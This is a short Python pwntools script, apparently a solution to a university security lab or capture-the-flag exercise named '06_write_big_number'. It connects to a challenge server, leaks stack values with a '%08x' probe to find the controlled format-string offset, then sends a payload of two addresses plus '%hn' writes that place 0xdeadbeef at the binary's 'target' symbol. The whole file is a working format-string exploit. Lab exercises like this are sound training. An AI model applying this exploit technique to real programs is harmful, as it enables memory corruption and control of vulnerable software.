from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 23196

# Step 1 - Verify that the 7th register has 41414141 (we control the 7th register)
s = remote(SERVER, PORT, timeout=9999)
s.sendline(b"AAAA.%08x.%08x.%08x.%08x.%08x.%08x.%08x")
response = s.recvline()
print(response)
s.close()

# Step 2 - Write to the 7th and 8th register
s = remote(SERVER, PORT, timeout=9999)
elf = ELF("06_write_big_number")
target_address = elf.symbols["target"]

half_addresses = [target_address, target_address + 2]
half_values = [0xbeef, 0xdead]

num_chars_1 = half_values[0]
num_chars_2 = half_values[1] - half_values[0]

payload = p32(half_addresses[0]) + p32(half_addresses[1])
payload += b'%' + str(num_chars_1 - len(payload)).encode() + b'x%7$hn'
payload += b'%' + str(num_chars_2).encode() + b'x%8$hn'

s.sendline(payload)
s.interactive()
